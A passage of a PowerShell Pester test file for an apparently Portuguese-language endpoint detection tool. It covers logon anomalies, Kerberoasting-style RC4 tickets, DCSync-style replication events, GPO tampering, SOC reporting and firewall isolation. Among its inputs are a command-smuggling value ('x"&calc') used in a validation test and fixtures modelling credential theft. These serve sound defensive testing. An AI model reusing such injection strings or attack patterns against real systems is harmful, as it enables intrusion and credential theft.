        InModuleScope MaisDetect.Protect -Parameters @{ T = $T } {
            Perfil 20 14
            if ($T -eq 'liberar') { 1..6 | ForEach-Object { Disparo 37 'linha|backup' $_ } }
            if ($T -eq 'limite') {
                1..6 | ForEach-Object { Disparo 39 'envio|C:\B\bkp.exe' $_ 23; Add-MDBehaviorSample -Tipo Envio -Caminho 'C:\B\bkp.exe' -Bytes 4GB -Quando (Get-Date).Date.AddDays(-$_).AddHours(23) }; Save-MDBehaviorProfile -Agora
            }
            if ($T -eq 'retirar') { Add-MDRuleException -Regra 37 -Alvo 'linha|v' -Rotulo 'v' | Out-Null; $p = Import-MDPolicy; $p.Regras.Excecoes[0].Em = (Get-Date).AddDays(-90).ToString('o'); Save-MDPolicyObject $p | Out-Null }
            else { Save-MDPolicyObject (Import-MDPolicy) | Out-Null }
            [void](Update-MDRecommendation)
            $i = @(Get-MDRecommendation | Where-Object Tipo -eq $T)[0]; $i | Should -Not -BeNullOrEmpty
            if ($T -eq 'limite') { $i.Dados.Bytes | Should -Be 6GB; $i.Dados.De | Should -Be 22; $i.Dados.Ate | Should -Be 1 }
            Test-MDRecommendationLowering -Id $i.Id -Acao Aplicar | Should -Be ($T -in 'liberar', 'limite')
            $f = { $x = (Import-MDPolicy).Regras; $x.Excecoes = @($x.Excecoes | Where-Object { $_ }); $x.Limites = @($x.Limites | Where-Object { $_ }); $x | ConvertTo-Json -Depth 6 }
            $antes = & $f
            (Set-MDRecommendation -Id $i.Id -Acao Aplicar -Usuario 'painel').Estado | Should -Be 'Aplicada'
            & $f | Should -Not -Be $antes
            { Set-MDRecommendation -Id $i.Id -Acao Aplicar } | Should -Throw
            [void](Update-MDRecommendation); @(Get-MDRecommendation -Id $i.Id)[0].Estado | Should -Be 'Aplicada'
            (Set-MDRecommendation -Id $i.Id -Acao Desfazer -Usuario 'painel').Estado | Should -Be 'Desfeita'
            if ($T -eq 'ativar') { Get-MDRuleStage -Id $i.Regra -Policy (Import-MDPolicy) | Should -Be 'Observar' } else { & $f | Should -Be $antes }
            @((Get-MDRegistro -Tipo 'Configuração').Itens | Where-Object Mensagem -like 'Recomendação aplicada*').Count | Should -Be 1
        }
    }
    It 'ignorada não volta no dia seguinte, volta se dobrar; situação que mudou recusa' {
        InModuleScope MaisDetect.Protect {
            Perfil 20 14; 1..5 | ForEach-Object { Disparo 37 'linha|b' $_ }; [void](Update-MDRecommendation)
            $id = @(Get-MDRecommendation | Where-Object Tipo -eq 'liberar')[0].Id
            [void](Set-MDRecommendation -Id $id -Acao Ignorar); [void](Update-MDRecommendation); (Get-MDRecommendation -Id $id).Estado | Should -Be 'Ignorada'
            1..5 | ForEach-Object { Disparo 37 'linha|b' $_ 5 }; [void](Update-MDRecommendation); (Get-MDRecommendation -Id $id).Estado | Should -Be 'Nova'
            Disparo 15 '' 0; { Set-MDRecommendation -Id $id -Acao Aplicar } | Should -Throw '*mudou*'
            @((Import-MDPolicy).Regras.Excecoes | Where-Object { $_ }).Count | Should -Be 0
        }
    }
}

Describe 'Contas, domínio e comportamento (52 a 58)' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); New-Item -ItemType Directory $env:MAISDETECT_HOME | Out-Null
        InModuleScope MaisDetect.Protect {
            $script:MDPerfil = $null; $script:MDEhControlador = $false; $script:MDContasServico = @{}; $script:MDContasServicoEm = Get-Date
            Mock Get-MDDomainControllerName { @{ 'dc01$' = $true } }; Mock Find-MDLogonOrigin { '10.0.0.77' }
            # Conta 'maria', de segunda a sexta das 8h às 18h, sempre de 10.0.0.x
            function script:Costume($dias = 20) {
                $s = New-MDBehaviorState; $s.Inicio = (Get-Date).AddDays(-$dias).ToString('yyyy-MM-dd'); $s.RedeDesde = $s.Inicio; $s.RedeUltimo = (Get-Date).ToString('yyyy-MM-dd')
                for ($i = 0; $i -lt [Math]::Min($dias, 14); $i++) { $s.Dias[(Get-Date).AddDays(-$i).ToString('yyyy-MM-dd')] = $true }
                $script:MDPerfil = $s
                foreach ($h in 8..18) { 1..2 | ForEach-Object { Add-MDBehaviorSample -Tipo Logon -Conta 'EMPRESA\Maria' -Ip '10.0.0.7' -Quando (Get-Date).Date.AddDays(-1).AddHours($h) } }
            }
            function script:Entra($conta, $ip, $hora, $dom = 'EMPRESA') { Invoke-MDAccountHabit -Logon @($ip, $conta, '3', '', $dom) -Ip $ip -Policy (Get-MDDefaultPolicy) -Estado $script:est -Quando (Get-Date).Date.AddHours($hora) }
            function script:Tiquete($serv, $enc = '0x17', $st = '0x0') { Invoke-MDDomainEvent -Fonte 'Tíquete de serviço (4769)' -Policy (Get-MDDefaultPolicy) -Estado $script:est -XmlTexto "<Event><EventData><Data Name='TargetUserName'>joao@EMPRESA.LOCAL</Data><Data Name='ServiceName'>$serv</Data><Data Name='TicketEncryptionType'>$enc</Data><Data Name='IpAddress'>::ffff:10.0.0.9</Data><Data Name='Status'>$st</Data></EventData></Event>" }
            function script:Copia($quem, $guid = '1131f6ad-9c07-11d1-f79f-00c04fc2dcd2', $sid = 'S-1-5-21-1-2-3-1105') { Invoke-MDDomainEvent -Fonte 'Cópia do diretório (4662)' -Policy (Get-MDDefaultPolicy) -Estado $script:est -XmlTexto "<Event><EventData><Data Name='SubjectUserSid'>$sid</Data><Data Name='SubjectUserName'>$quem</Data><Data Name='SubjectDomainName'>EMPRESA</Data><Data Name='SubjectLogonId'>0x5</Data><Data Name='AccessMask'>0x100</Data><Data Name='Properties'>%%7688 {$guid} {19195a5b-6da0-11d0-afd3-00c04fd930c9}</Data></EventData></Event>" }
            function script:Vistos($regra) { return , @((Get-MDRegistro).Itens | Where-Object Regra -eq $regra) }
            $script:est = New-MDRuleState
        }
    }
    AfterAll { InModuleScope MaisDetect.Protect { $script:MDPerfil = $null; $script:MDEhControlador = $null; $script:MDContasServico = $null; Remove-Item function:Costume, function:Entra, function:Tiquete, function:Copia, function:Vistos -ErrorAction SilentlyContinue } }

    It 'regra 52: <Conta> às <H>h de <Ip>, <D> dias aprendidos: <N>' -ForEach @(
        @{ Conta = 'maria'; H = 3; Ip = '10.0.0.7'; D = 20; N = 1 }, @{ Conta = 'maria'; H = 19; Ip = '10.0.0.7'; D = 20; N = 0 }, @{ Conta = 'maria'; H = 7; Ip = '10.0.0.9'; D = 20; N = 0 }
        @{ Conta = 'maria'; H = 10; Ip = '10.9.9.7'; D = 20; N = 1 }, @{ Conta = 'maria'; H = 3; Ip = '203.0.113.7'; D = 20; N = 2 }, @{ Conta = 'maria'; H = 3; Ip = '10.9.9.7'; D = 10; N = 0 }
        @{ Conta = 'novato'; H = 3; Ip = '10.0.0.7'; D = 20; N = 0 }, @{ Conta = 'PC01$'; H = 3; Ip = '10.0.0.7'; D = 20; N = 0 }
    ) { InModuleScope MaisDetect.Protect -Parameters @{ Conta = $Conta; H = $H; Ip = $Ip; D = $D; N = $N } { Costume $D; [void](Entra $Conta $Ip $H); [void](Entra $Conta $Ip $H); (Vistos 52).Count | Should -Be $N } }
    It 'regra 52: conta de serviço não tem costume, e o próprio login só entra no aprendizado depois' {
        InModuleScope MaisDetect.Protect {
            Costume; $script:MDContasServico = @{ maria = $true }; [void](Entra 'maria' '10.0.0.7' 3); (Vistos 52).Count | Should -Be 0
            $script:MDContasServico = @{}; $t = (Get-Date).Date.AddHours(3).Ticks
            Invoke-MDLogonRule -Logon @('10.0.0.7', 'maria', '3', "$t", 'EMPRESA') -Policy (Get-MDDefaultPolicy) -Estado $script:est | Should -Be 'Só observou'; (Vistos 52)[0].Mensagem | Should -Match '03:00.*entre 8h e 19h'
        }
    }
    It 'regra 53: foto de <D> dias, domínio <Dom>: <N>' -ForEach @(@{ D = 120; Dom = 'local'; N = 1 }, @{ D = 30; Dom = 'local'; N = 0 }, @{ D = 120; Dom = 'EMPRESA'; N = 0 }, @{ D = 0; Dom = 'local'; N = 0 }) {
        InModuleScope MaisDetect.Protect -Parameters @{ D = $D; Dom = $Dom; N = $N } {
            $env:COMPUTERNAME = 'SRV01'; if ($Dom -eq 'local') { $Dom = 'SRV01' }
            $script:q = (Get-Date).AddDays(-$D); Mock Read-MDLastLogon { if ($script:q.Date -eq (Get-Date).Date) { @{} } else { @{ 'ex.func' = $script:q } } }
            Update-MDLastLogonPhoto $script:est; $script:est = New-MDRuleState   # relê do disco, como depois de reiniciar
            [void](Entra 'ex.func' '10.0.0.7' 10 $Dom); [void](Entra 'ex.func' '10.0.0.7' 11 $Dom); (Vistos 53).Count | Should -Be $N
            Update-MDLastLogonPhoto $script:est; Should -Invoke Read-MDLastLogon -Times 1 -Exactly
        }
    }
    It 'regra 54: 5 serviços com RC4 disparam uma vez; AES, máquina, erro e repetido não' {
        InModuleScope MaisDetect.Protect {
            1..6 | ForEach-Object { Tiquete "svc$_" '0x12' }; 1..6 | ForEach-Object { Tiquete "SRV$_`$" }; 1..6 | ForEach-Object { Tiquete "svc$_" '0x17' '0x20' }; 1..6 | ForEach-Object { Tiquete 'svc1' }; (Vistos 54).Count | Should -Be 0
            2..5 | ForEach-Object { Tiquete "svc$_" }; $v = Vistos 54; $v.Count | Should -Be 1; $v[0].Origem | Should -Be '10.0.0.9'
        }
    }
    It 'regra 55: conta comum dispara; controlador, SYSTEM e outra permissão não; Entra Connect avisa uma vez' {
        InModuleScope MaisDetect.Protect {
            Copia 'DC01$'; Copia 'SYSTEM' '1131f6ad-9c07-11d1-f79f-00c04fc2dcd2' 'S-1-5-18'; Copia 'joao' '00299570-246d-11d0-a768-00aa006e0529'; (Vistos 55).Count | Should -Be 0
            Copia 'joao' | Should -Be 'Avisou'; (Vistos 55)[0].Gravidade | Should -Be 'Critico'; (Vistos 55)[0].Origem | Should -Be '10.0.0.77'
            Copia 'PC09$' | Should -Be 'Avisou'
            Copia 'MSOL_ab12' | Should -Be 'Avisou'; Copia 'MSOL_ab12' | Should -Be ''
            Copia 'spfarm' '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2' | Should -Be 'Avisou'; (Vistos 55)[0].Gravidade | Should -Be 'Alerta'
        }
    }
    It 'regra 56: base calada, versão nova avisa uma vez, arquivo sem versão espera, a própria implantação não conta' {
        InModuleScope MaisDetect.Protect {
            $script:MDEhControlador = $true; Mock Get-MDGpoName { 'Senhas' }; Mock Get-MDGpoAuthor { '' }
            $g = '{31B2F340-016D-11D2-945F-00C04FB984F9}'; $script:raiz = Join-Path $TestDrive ([guid]::NewGuid()); $p = Join-Path $script:raiz "empresa.local/Policies/$g"; New-Item -ItemType Directory "$p/Machine" | Out-Null
            Mock Get-MDRegistryValue { [pscustomobject]@{ Existe = $true; Valor = $script:raiz } } -ParameterFilter { $Name -eq 'SysVol' }
            function Grava($v, $min) { "[General]`nVersion=$v" | Set-Content "$p/GPT.INI"; (Get-Item "$p/GPT.INI").LastWriteTime = (Get-Date).AddMinutes($min) }
            function Confere { $script:est.ProxGpo = [datetime]::MinValue; Invoke-MDGpoMinute -Policy (Get-MDDefaultPolicy) -Estado $script:est; (Vistos 56).Count }
            Grava 3 -60; Confere | Should -Be 0; Confere | Should -Be 0
            Grava 4 -50; Confere | Should -Be 1; (Vistos 56)[0].Mensagem | Should -Match "'Senhas' foi alterada.*computadores"
            Grava 5 -40; Confere | Should -Be 1; $script:est.Avisos.Clear()
            'x' | Set-Content "$p/Machine/a.ps1"; Confere | Should -Be 1; Confere | Should -Be 2; (Vistos 56)[0].Mensagem | Should -Match 'sem a versão mudar'; $script:est.Avisos.Clear()
            Grava 6 1; @{ Id = $g.Trim('{}').ToLower(); Versao = 6; Em = (Get-Date).ToUniversalTime().Ticks; Gravando = $false } | ConvertTo-Json | Set-Content (Join-Path $env:MAISDETECT_HOME 'gpo-propria.json'); Confere | Should -Be 2
            Grava 7 2; Confere | Should -Be 3
            $n = Join-Path $script:raiz 'empresa.local/Policies/{6AC1786C-016F-11D2-945F-00C04FB984F9}'; New-Item -ItemType Directory $n | Out-Null; "Version=1" | Set-Content "$n/GPT.INI"; Confere | Should -Be 4
            Remove-Item $n -Recurse; Confere | Should -Be 5
        }
    }
    It 'regra 57: <C> assinatura <A>: <R>' -ForEach @(
        @{ C = 'C:\Users\joao\AppData\Local\x\novo.exe'; A = 'Invalida'; R = 'Só observou' }, @{ C = 'C:\Sistemas\novo.exe'; A = 'Invalida'; R = 'Só observou' }, @{ C = 'C:\Users\joao\AppData\Local\y\z.exe'; A = 'Valida'; R = 'Só observou' }
        @{ C = 'C:\Users\joao\AppData\Local\App\app-1.0.9\App.exe'; A = 'Valida'; R = '' }, @{ C = 'C:\Users\joao\AppData\Local\App\app-1.0.9\App.exe'; A = 'Invalida'; R = 'Só observou' }
    ) {
        InModuleScope MaisDetect.Protect -Parameters @{ C = $C; A = $A; R = $R } {
            $script:ass = $A; Mock Get-MDFileSignature { $script:ass }
            Costume; Add-MDBehaviorSample -Tipo Internet -Caminho 'C:\Users\joao\AppData\Local\App\app-1.0.8\App.exe'
            Invoke-MDNetworkFinding -Achado @('novo', '50', $C, '203.0.113.9:443') -Policy (Get-MDDefaultPolicy) -Estado $script:est | Should -Be $R
            Invoke-MDNetworkFinding -Achado @('novo', '50', $C, '203.0.113.9:443') -Policy (Get-MDDefaultPolicy) -Estado $script:est | Should -Be ''
        }
    }
    It 'regra 57: assinado em Arquivos de Programas só vai para o registro; aprendizado curto da rede não avisa, mas aprende' {
        InModuleScope MaisDetect.Protect {
            Mock Get-MDFileSignature { 'Valida' }; Costume; [void](Invoke-MDNewInternet -Caminho 'C:\Program Files\A\a.exe' -Policy (Get-MDDefaultPolicy) -Estado $script:est); (Vistos 57)[0].Acao | Should -Be 'Só registrou'
            Mock Get-MDFileSignature { 'Invalida' }; $script:MDPerfil.RedeDesde = (Get-Date).AddDays(-5).ToString('yyyy-MM-dd')
            Invoke-MDNewInternet -Caminho 'C:\x\b.exe' -Policy (Get-MDDefaultPolicy) -Estado $script:est | Should -Be ''; $script:MDPerfil.Programas['c:\x\b.exe'].Internet | Should -BeTrue
            (Get-MDLearningLeft) -join ',' | Should -Be '0,9'; (Get-MDRule | Where-Object Id -eq 57).Nota | Should -Match '9 dia'
            Save-MDBehaviorProfile -Agora; (Read-MDBehaviorProfile).RedeDesde | Should -Be $script:MDPerfil.RedeDesde
            $script:MDPerfil = $null; (Get-MDLearningLeft) -join ',' | Should -Be '0,9'
        }
    }
    It 'regra 58: <C> (<A>) em <D>: <R>' -ForEach @(
        @{ C = 'C:\Users\joao\x.exe'; A = 'Invalida'; D = '203.0.113.9:443'; R = 'Só observou' }, @{ C = 'C:\Program Files\Google\Chrome\Application\chrome.exe'; A = 'Valida'; D = '203.0.113.9:443'; R = '' }
        @{ C = 'C:\Users\joao\AppData\Local\Temp\chrome.exe'; A = 'Invalida'; D = '203.0.113.9:443'; R = 'Só observou' }, @{ C = 'C:\Users\joao\x.exe'; A = 'Invalida'; D = '203.0.113.9:993'; R = '' }
        @{ C = 'C:\Windows\System32\svchost.exe'; A = 'Valida'; D = '203.0.113.9:443'; R = '' }, @{ C = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; A = 'Valida'; D = '203.0.113.9:443'; R = 'Só observou' }
    ) {
        InModuleScope MaisDetect.Protect -Parameters @{ C = $C; A = $A; D = $D; R = $R } {
            $env:windir = 'C:\Windows'; $script:ass = $A; Mock Get-MDFileSignature { $script:ass }; Mock Get-MDProcessBrief { @{ Linha = 'powershell -File C:\x\a.ps1'; Pai = ''; PaiCaminho = '' } }
            Invoke-MDNetworkFinding -Achado @('batida', '50', $C, $D, '20', '60', '5', '61') -Policy (Get-MDDefaultPolicy) -Estado $script:est | Should -Be $R
        }
    }
    It 'fora de controlador de domínio as regras 54 a 56 dizem isso e não escutam nada' {
        InModuleScope MaisDetect.Protect {
            @(Get-MDRule | Where-Object { $_.Id -in 54, 55, 56 -and $_.Nota -eq 'Só vale em controlador de domínio.' }).Count | Should -Be 3
            Mock Set-MDHardening { }; Enable-MDDomainAudit (Get-MDDefaultPolicy); Should -Invoke Set-MDHardening -Times 0
            $script:MDEhControlador = $true; Enable-MDDomainAudit (Get-MDDefaultPolicy); Should -Invoke Set-MDHardening -Times 2 -Exactly
        }
    }
    It 'desligar uma regra que tem escuta própria refaz a escuta' {
        InModuleScope MaisDetect.Protect {
            $a = Get-MDRuleSignature (Get-MDDefaultPolicy)
            foreach ($i in @(, 54), @(, 55), @(57, 58)) { $p = Get-MDDefaultPolicy; $e = New-Object PSObject; foreach ($k in $i) { $e | Add-Member -NotePropertyName "$k" -NotePropertyValue 'Desligado' }; $p | Add-Member -NotePropertyName Regras -NotePropertyValue ([pscustomobject]@{ Estagios = $e }) -Force; Get-MDRuleSignature $p | Should -Not -Be $a }
        }
    }
}

Describe 'Envio ao SOC' {
    BeforeEach { $script:pastaVelha = $env:MAISDETECT_HOME; $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid().ToString('N')); [void][IO.Directory]::CreateDirectory((Join-Path $env:MAISDETECT_HOME 'registros')) }
    AfterEach { $env:MAISDETECT_HOME = $script:pastaVelha }
    It 'Le a fila em ordem, atravessa os dias e so usa linha completa' {
        InModuleScope MaisDetect.Protect {
            $script:MDRegistroPasta = ''
            $reg = Get-MDRegistroFolder
            $ontem = (Get-Date).AddDays(-1).ToString('yyyy-MM-dd'); $hoje = (Get-Date).ToString('yyyy-MM-dd')
            [IO.File]::WriteAllText("$reg/$ontem.jsonl", ((1..450 | ForEach-Object { '{"Id":"a' + $_ + '","Mensagem":"ação"}' }) -join "`r`n") + "`r`n")
            [IO.File]::WriteAllText("$reg/$hoje.jsonl", "{`"Id`":`"b1`"}`r`nlixo`r`n{`"Id`":`"b2`"}`r`n{`"Id`":`"cort")
            $s = New-MDSocState; $s.Dia = $ontem
            $ids = @(); $voltas = 0
            while ($voltas -lt 10) { $voltas++; $l = Get-MDSocBatch $s; if ($l.Linhas.Count -eq 0) { break }; $ids += @($l.Linhas | ForEach-Object { ($_ | ConvertFrom-Json).Id }); $s.Dia = $l.Dia; $s.Pos = $l.Pos }
            $ids.Count | Should -Be 452
            $ids[449] | Should -Be 'a450'; $ids[451] | Should -Be 'b2'
            $s.Dia | Should -Be $hoje
            [IO.File]::AppendAllText("$reg/$hoje.jsonl", "ada`"}`r`n")
            (Get-MDSocBatch $s).Linhas | Should -Be '{"Id":"cortada"}'
        }
    }
    It 'So alerta e critico adiantam o envio, tambem na virada do dia' {
        InModuleScope MaisDetect.Protect {
            $script:MDRegistroPasta = ''
            $s = New-MDSocState; $s.Dia = (Get-Date).AddDays(-1).ToString('yyyy-MM-dd')
            Write-MDRegistro -Tipo 'Teste' -Gravidade 'Info' -Mensagem 'x'
            Test-MDSocUrgent $s | Should -BeFalse
            Write-MDRegistro -Tipo 'Teste' -Gravidade 'Critico' -Mensagem 'x'
            Test-MDSocUrgent $s | Should -BeTrue
            Test-MDSocUrgent $s | Should -BeFalse
        }
    }
    It 'Entende o endereco digitado na aba Sistema' {
        InModuleScope MaisDetect.Protect {
            Resolve-MDSocAddress ' 200.10.20.30 ' | Should -Be 'https://200.10.20.30:9443'
            Resolve-MDSocAddress 'https://soc.empresa.com.br/' | Should -Be 'https://soc.empresa.com.br:9443'
            Resolve-MDSocAddress 'soc:9500' | Should -Be 'https://soc:9500'
            foreach ($x in '', 'a b', 'x"&calc', 'http://a/b', '1.2.3.4:99999') { { Resolve-MDSocAddress $x } | Should -Throw }
            { Resolve-MDSocAddress '1.2.3.4:9444' } | Should -Throw '*painel*'
            New-MDSocKey | Should -Match '^mdm_[0-9a-f]{64}$'
            Get-MDSocCheckCode 'ABC' ('mdm_' + 'a' * 64) | Should -Be 'JFGI-KKJ2'
        }
    }
    It 'O codigo de conferencia continua a vista depois de o SOC aceitar' {
        InModuleScope MaisDetect.Protect {
            Mock Get-MDSocConfigPath { Join-Path $TestDrive 'soc-envio.json' }
            [IO.File]::WriteAllText((Join-Path $TestDrive 'soc-envio.json'), '{"Url":"https://10.0.0.1:9443","Cliente":"X","Aguardando":false,"Codigo":"JFGI-KKJ2"}')
            $s = Get-MDSocStatus
            $s.Codigo | Should -Be 'JFGI-KKJ2'; $s.Aguardando | Should -BeFalse
        }
    }
    It 'Arquivo que e a propria trava: marca para sair uma vez, solta e confere' {
        InModuleScope MaisDetect.Protect {
            $script:MDRegistroPasta = ''
            $a = Join-Path $TestDrive 'preso.tmp'; [IO.File]::WriteAllText($a, 'x')
            $t = New-Object IO.FileStream($a, 'Open', 'Read', ([IO.FileShare]::ReadWrite -bor [IO.FileShare]::Delete))
            $script:some = 0
            Mock Remove-Item { $script:some++ } -ParameterFilter { $LiteralPath -eq $a }
            Mock Test-Path { $t.CanRead } -ParameterFilter { $LiteralPath -eq $a }
            (Move-MDFileToQuarantine -Caminho $a -Dias 0 -SemMemoria -SemReinicio -Trava $t).Removido | Should -BeTrue
            $script:some | Should -Be 1
        }
    }
    It 'Recusa endereco sem HTTPS, codigo cortado e falta da impressao digital' {
        { Connect-MDSoc -Url 'http://10.0.0.1:9443' -Codigo ('mds_' + '0' * 48) -Pin ('A' * 64) } | Should -Throw '*https*'
        { Connect-MDSoc -Url 'https://10.0.0.1:9443' -Codigo 'mds_123' -Pin ('A' * 64) } | Should -Throw '*incompleto*'
        { Connect-MDSoc -Url 'https://10.0.0.1:9443' -Codigo ('mds_' + '0' * 48) -Pin 'x' } | Should -Throw '*digital*'
    }
}

Describe 'Ordens do SOC' {
    BeforeEach { $script:pastaVelha = $env:MAISDETECT_HOME; $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid().ToString('N')); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME); InModuleScope MaisDetect.Protect { $script:MDRegistroPasta = '' } }
    AfterEach { $env:MAISDETECT_HOME = $script:pastaVelha }
    It 'Faixas de IP deixam de fora so o que foi pedido' {
        InModuleScope MaisDetect.Protect {
            (Get-MDIpRest '10.0.0.5') -join ' ' | Should -Be '0.0.0.0-10.0.0.4 10.0.0.6-126.255.255.255 128.0.0.0-255.255.255.255'
            (Get-MDIpRest '10.0.0.5', '10.0.0.6', '255.255.255.255', '10.0.0.5') -join ' ' | Should -Be '0.0.0.0-10.0.0.4 10.0.0.7-126.255.255.255 128.0.0.0-255.255.255.254'
            (Get-MDIpRest @()) -join ' ' | Should -Be '0.0.0.0-126.255.255.255 128.0.0.0-255.255.255.255'
        }
    }
    It 'Isola, renova, volta e devolve o firewall como estava' {
        InModuleScope MaisDetect.Protect {
            $script:regras = @(); $script:perfis = @{ Domain = 'True'; Private = 'False'; Public = 'True' }
            Mock New-NetFirewallRule { $script:regras += [pscustomobject]@{ Nome = $DisplayName; Remoto = $RemoteAddress; Porta = $RemotePort } }
            Mock Get-NetFirewallRule { $script:regras }
            Mock Remove-NetFirewallRule { $script:regras = @() }
            Mock Get-NetFirewallProfile { foreach ($k in 'Domain', 'Private', 'Public') { [pscustomobject]@{ Name = $k; Enabled = $script:perfis[$k]; AllowLocalFirewallRules = 'NotConfigured' } } }
            Mock Set-NetFirewallProfile { foreach ($k in $Name) { $script:perfis[$k] = "$Enabled" } }
            Mock Get-Service { [pscustomobject]@{ Status = 'Running' } }
            Mock Register-MDSocReturnTask { }; Mock Remove-MDSchedulerTask { }; Mock Send-MDUserNotice { }
            if (-not ('MaisDetect.CentralHttp' -as [type])) {
                Add-Type 'namespace MaisDetect { public static class CentralHttp { public static string Codigo = "200"; public static System.Threading.Tasks.Task<string[]> Enviar(string a, string b, string c, string d) { return System.Threading.Tasks.Task.FromResult(new string[] { Codigo, "" }); } } }'
            }
            [IO.File]::WriteAllText((Get-MDSocConfigPath), '{"Url":"https://203.0.113.9:9443","Chave":"mdm_x","Pin":"AA"}')
            $ate = Set-MDSocIsolation -Horas 4 -Motivo 'teste' -Quem 'SOC: ana'
            ($ate - (Get-Date)).TotalHours | Should -BeGreaterThan 3.9
            $script:regras.Count | Should -Be 10
            $script:perfis['Private'] | Should -Be 'True'
            @($script:regras | Where-Object { $_.Nome -like '*(SOC TCP)' })[0].Porta -join ',' | Should -Be '1-9442,9444-65535'
            @(Get-MDAction -Status Ativa | Where-Object { $_.Tipo -eq 'IsolamentoSoc' }).Count | Should -Be 1
            [void](Set-MDSocIsolation -Horas 8 -Motivo 'mais' -Quem 'SOC: ana')
            $script:regras.Count | Should -Be 10
            ((Get-MDSocIsolation).Ate - (Get-Date)).TotalHours | Should -BeGreaterThan 7.9
            Restore-MDSocNetwork -SoVencido
            Get-MDSocIsolation | Should -Not -BeNullOrEmpty
            Restore-MDSocNetwork
            $script:regras.Count | Should -Be 0
            $script:perfis['Private'] | Should -Be 'False'
            Get-MDSocIsolation | Should -BeNullOrEmpty
            @(Get-MDAction -Status Ativa | Where-Object { $_.Tipo -eq 'IsolamentoSoc' }).Count | Should -Be 0
            # Sem contato com o SOC, desfaz e continua na rede
            if ([MaisDetect.CentralHttp].GetField('Codigo')) {
                [MaisDetect.CentralHttp]::Codigo = '0'; Mock Start-Sleep { }
                { Set-MDSocIsolation -Horas 4 -Motivo 'teste' -Quem 'x' } | Should -Throw '*continua na rede*'
                $script:regras.Count | Should -Be 0; Get-MDSocIsolation | Should -BeNullOrEmpty
                [MaisDetect.CentralHttp]::Codigo = '200'
            }
        }
    }
    It 'Isolamento vencido ou com arquivo estragado volta sozinho' {
        InModuleScope MaisDetect.Protect {
            Mock Get-NetFirewallRule { }; Mock Remove-MDSchedulerTask { }; Mock Set-NetFirewallProfile { }
            Save-MDSocIsolation -Ate (Get-Date).AddMinutes(-1) -Id '' -Quem 'x' -Motivo 'y' -Desligados @()
            Step-MDSocOrder (New-MDSocState)
            [IO.File]::Exists((Get-MDSocIsolationPath)) | Should -BeFalse
            [IO.File]::WriteAllText((Get-MDSocIsolationPath), 'lixo')
            Remove-MDExpiredBlock -Confirm:$false
            [IO.File]::Exists((Get-MDSocIsolationPath)) | Should -BeFalse
        }
    }
    It 'Ordem repetida nao roda de novo e acao fora da lista e recusada' {
        InModuleScope MaisDetect.Protect {
            [IO.File]::WriteAllText((Get-MDSocConfigPath), '{"Url":"https://203.0.113.9:9443","Chave":"mdm_x","Pin":"AA"}')
            $s = New-MDSocState
            Add-MDSocOrder $s '{"Ordens":[{"Id":100,"Tipo":"liberar","Par":{}},{"Id":101,"Tipo":"rodar","Par":{}},{"Id":102,"Tipo":"isolar","Par":{"Horas":4}}]}'
            $s.Ordens.Fila.Count | Should -Be 2
            $s.Ordens.Fila.Peek().Tipo | Should -Be 'isolar'
            [IO.File]::ReadAllText((Join-Path (Get-MDSocOrderFolder) '101.res.json')) | Should -Match 'Falhou'
            $n = New-MDSocState
            Add-MDSocOrder $n '{"Ordens":[{"Id":100,"Tipo":"liberar","Par":{}},{"Id":102,"Tipo":"isolar","Par":{}}]}'
            $n.Ordens.Fila.Count | Should -Be 0
            Set-MDSocAction -Aceitar $false
            (Get-MDSocStatus).RecusarAcoes | Should -BeTrue
            Add-MDSocOrder $n '{"Ordens":[{"Id":103,"Tipo":"reiniciar","Par":{}}]}'
            $n.Ordens.Fila.Count | Should -Be 0
        }
    }
    It 'Separa programa e argumentos do desinstalador' {
        InModuleScope MaisDetect.Protect {
            (Split-MDCommand '"C:\Arq uivos\a\unins000.exe" /x') -join '|' | Should -Be 'C:\Arq uivos\a\unins000.exe|/x'
            (Split-MDCommand 'C:\Arq uivos\a\un.exe /S /D=1') -join '|' | Should -Be 'C:\Arq uivos\a\un.exe|/S /D=1'
            (Split-MDCommand 'rundll32 abc')[0] | Should -Be ''
        }
    }
}

Describe 'Winthor, Oracle, compartilhamentos e rede (59 a 69)' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); New-Item -ItemType Directory $env:MAISDETECT_HOME | Out-Null
        InModuleScope MaisDetect.Protect {
            $script:MDContasServico = @{}; $script:MDContasServicoEm = Get-Date; $script:MDEssCache = @(); $script:MDEssEm = Get-Date
            Mock Find-MDLogonOrigin { '' }; Mock Suspend-MDProcess { [pscustomobject]@{ Id = 'ABC' } }; Mock Block-MDInternalMachine { 'Bloqueou' }; Mock Get-MDHitTarget { '' }
            function script:Vistos($regra) { return , @((Get-MDRegistro).Itens | Where-Object Regra -eq $regra) }
            function script:Avisos59($regra) { return , @((Get-MDRegistro).Itens | Where-Object { $_.Regra -eq $regra -and $_.Acao -ne 'Só registrou' }) }
            function script:Idade($nome, $dias, $itens = @()) { $b = @{ "#inicio|$((Get-Date).AddDays(-$dias).ToString('yyyy-MM-dd'))" = $true }; foreach ($i in $itens) { $b[$i] = $true }; Save-MDBase $nome $b }
            function script:Proc($cam, $pai = '', $linha = '', $usu = 'EMP\joao') { [pscustomobject]@{ PaiPid = 0; LogonId = '0x1'; UsuarioAlvo = ''; Pid = 500; Nome = $cam.Split('\')[-1]; Caminho = $cam; Linha = $linha; Usuario = $usu; Pai = $pai } }
            $script:est = New-MDRuleState; $script:est.Locais = @('10.0.0.1'); $script:pol = Get-MDDefaultPolicy
        }
    }
    AfterAll { InModuleScope MaisDetect.Protect { $script:MDContasServico = $null; $script:MDEssCache = $null; Remove-Item function:Vistos, function:Avisos59, function:Idade, function:Proc -ErrorAction SilentlyContinue }; Remove-Item env:MAISDETECT_HOME -ErrorAction SilentlyContinue }

    It 'catálogo: só a 60, a 65 e a 66 ativadas entre as novas' {
        InModuleScope MaisDetect.Protect { $r = @(Get-MDRule -SemContagem); (@($r | Where-Object { $_.Id -ge 59 -and $_.Id -le 69 -and $_.Estagio -eq 'Ativado' } | ForEach-Object Id) -join ',') | Should -Be '60,65,66'; @($r | Where-Object { $_.Id -ge 59 -and $_.Estagio -notin 'Ativado', 'Observar' }).Count | Should -Be 0 }
    }
    It 'política gravada antes ganha o grupo do Winthor' {
